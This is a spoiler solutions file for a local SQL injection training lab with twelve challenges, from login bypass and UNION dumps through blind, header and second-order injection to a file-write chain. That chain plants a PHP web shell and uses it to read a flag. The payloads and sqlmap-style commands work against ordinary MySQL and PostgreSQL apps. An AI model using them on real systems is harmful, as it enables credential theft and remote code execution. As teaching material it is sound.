# Solutions · SQL injection (Thockwell)

Spoilers. Flags are random for every new container, so this file shows where each one lives and how
to reach it. `tests/solve.py` does the same over HTTP.

Shop: `http://127.0.0.1:8110` · Trade portal: `http://127.0.0.1:8111`

| # | Challenge | Where | Technique | Flag in |
|---|-----------|-------|-----------|---------|
| 1 | Staff sign-in | `POST /staff/login` | Authentication bypass | manager notice board |
| 2 | Product search | `/search?q=` | UNION | `promo_codes.code` |
| 3 | Stock badge | `/product?id=` | Error-based | `suppliers.portal_password` |
| 4 | Username availability | `/api/handle?u=` | Boolean blind | `members.api_key` (admin) |
| 5 | Visitor cookie | cookie `tw_vid` | Time-based blind | `ad_partners.postback_secret` |
| 6 | Sort by | `/shop?sort=` | ORDER BY | `settings.v` |
| 7 | Sign-up form | `POST /account/register` | INSERT | `/account/insider` |
| 8 | Order tracker | `/track?ref=` | Filter bypass | `carrier_portals.password` |
| 9 | My orders | `/account/orders` | Second-order | `gift_cards.code` |
| 10 | Shop pulse | header `User-Agent` | INSERT through a header | `dashboards.share_token` |
| 11 | Store pickup | `POST /api/pickup` (JSON) | PostgreSQL, error-based | `api_clients.secret` |
| 12 | Trade portal | `/pricelist?cat=` | File read, file write, shell | `/flag.txt` |

---

## 1 · Staff sign-in

`WHERE username = '<input>' AND password = '<md5>'`. `' OR 1=1-- -` logs you in as the first row,
a packer, and packers do not see the notice with the flag. Ask for the role you want:

```
username:  ' OR role='manager'-- -
password:  anything
```

## 2 · Product search

`WHERE name LIKE '%<input>%'`, four columns, the second and fourth are printed.

```
' ORDER BY 4-- -                    works        ' ORDER BY 5-- -      500
zz' UNION SELECT 1,table_name,3,4 FROM information_schema.tables WHERE table_schema=database()-- -
zz' UNION SELECT 1,code,3,note FROM promo_codes-- -
```

```bash
python3 labs/sql-injection/scripts/sqli_union_multi.py --engine mysql --url 'http://127.0.0.1:8110/search?q=*' \
  --cols 4 --vis 2 --table promo_codes --dumpcols code,note
```

## 3 · Stock badge

Numeric `WHERE product_id = <input>`. Nothing from the query is printed, but the database error is.
The error shows 32 characters at most, so read long values in pieces.

```
1 AND extractvalue(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())))
1 AND extractvalue(1,concat(0x7e,(SELECT portal_password FROM suppliers LIMIT 0,1)))
```

```bash
python3 labs/sql-injection/scripts/sqli_error_multi.py --engine mysql --url 'http://127.0.0.1:8110/product?id=1*' \
  --prefix ' ' --table suppliers --dumpcols name,portal_password
```

## 4 · Username availability

The sign-up form asks `/api/handle?u=` whether a name is free. The answer is one bit:
`{"available":false}` when the query returns a row.

```
no-such-handle' OR 1=1-- -      false (taken)
no-such-handle' OR 1=2-- -      true  (free)
no-such-handle' OR (SELECT ascii(substr(api_key,1,1)) FROM members WHERE username='admin')>77-- -
```

```bash
python3 labs/sql-injection/scripts/sqli_boolean.py --engine mysql --url 'http://127.0.0.1:8110/api/handle?u=*' \
  --false-mark '"available":true' --expr "(SELECT api_key FROM members WHERE username='admin')"
```

## 5 · Visitor cookie

Every page looks the visitor up by the `tw_vid` cookie. Nothing changes on the page, whatever the
query returns: only time is left. The subquery form runs the delay once, not once per row.

```
Cookie: tw_vid=x'%20OR%20(SELECT%201%20FROM%20(SELECT%20IF((1=1),SLEEP(3),0))t)--%20-
... IF((SELECT ascii(substr(postback_secret,1,1)) FROM ad_partners WHERE name='clickhaus')>77,SLEEP(1),0) ...
```

sqlmap finds it with `--level 2 --cookie 'tw_vid=x*' --technique T`.

## 6 · Sort by

`ORDER BY <input>`. No UNION here and no error on the page: make the order answer.

```
/shop?cat=switches&sort=(CASE WHEN (1=1) THEN price ELSE name END)     cheapest first
/shop?cat=switches&sort=(CASE WHEN (1=2) THEN price ELSE name END)     alphabetical
... WHEN ((SELECT ascii(substr(v,1,1)) FROM settings WHERE k='payments.webhook_secret')>77) ...
```

## 7 · Sign-up form

The "How did you hear about us?" field goes straight into the `INSERT`, right before the tier:
`VALUES ('<user>', '<email>', '<hash>', '<heard>', 'standard')`. Close the value and write your own tier.

```
heard = friend', 'insider')-- -
```

Sign in with that account and open `/account/insider`.

## 8 · Order tracker

A filter runs before the query: any whitespace is a 403, and `union`, `select`, `and`, `or` are
removed once, in any case. Use comments as spaces and nest the keywords so that removing the inner
one leaves the word you wanted. Mind the `or` hidden in `password` and `carrier_portals`.

```
x'/**/uniunionon/**/selselectect/**/1,passwoorrd,3,4/**/from/**/carrier_poorrtals/**/where/**/carrier='SwiftParcel'#
```

Send `#` as `%23`.

## 9 · My orders

Sign-up stores the username safely. The orders page then reads it back from the session and joins
it into a query. Register the payload as a username, sign in and open **My orders**. Each attempt
needs a new account.

```
zz' UNION SELECT code,balance,issued_to,4 FROM gift_cards-- -
```

## 10 · Shop pulse

Every page view is written to a table with your `User-Agent`, and `/pulse` lists the latest ones.
The header lands inside an `INSERT ... VALUES ('<path>', '<agent>', NOW())`: add a row of your own
whose agent is the secret.

```
User-Agent: Mozilla/5.0', NOW()), ((SELECT share_token FROM dashboards WHERE id=1), 'x
```

Request any page with it, then read `/pulse`.

## 11 · Store pickup

The pickup button posts JSON to `/api/pickup`. This one talks to PostgreSQL and returns its errors.

```json
{"sku":"' AND 1=CAST((SELECT secret FROM api_clients WHERE name='pickup-kiosk') AS int)--"}
```

```bash
python3 labs/sql-injection/scripts/sqli_error_multi.py --engine postgres --method POST \
  --url 'http://127.0.0.1:8110/api/pickup' --header 'Content-Type: application/json' \
  --data '{"sku":"*"}' --op AND --suffix=-- --table api_clients --dumpcols name,secret
```

## 12 · Trade portal

The portal's price list needs no account: `/pricelist?cat=1` is numeric and prints four columns.

1. **Privileges.** `-1 UNION SELECT 1,group_concat(privilege_type),3,4 FROM information_schema.user_privileges-- -` shows `FILE`.
2. **Read.** `-1 UNION SELECT LOAD_FILE('/etc/apache2/sites-enabled/000-default.conf'),2,3,4-- -` gives the document root.
   `LOAD_FILE('/flag.txt')` is `NULL`: the file belongs to the web user and the database cannot read it.
3. **Write.** The CSV export writes into `exports/` under the document root, so the database can
   write there:

   ```
   -1 UNION SELECT '<?php system($_GET["c"]); ?>','','','' INTO OUTFILE '<docroot>/exports/s1.php'-- -
   ```
4. **Run.** `/exports/s1.php?c=cat /flag.txt`

`OUTFILE` never overwrites: use a new file name for every attempt.
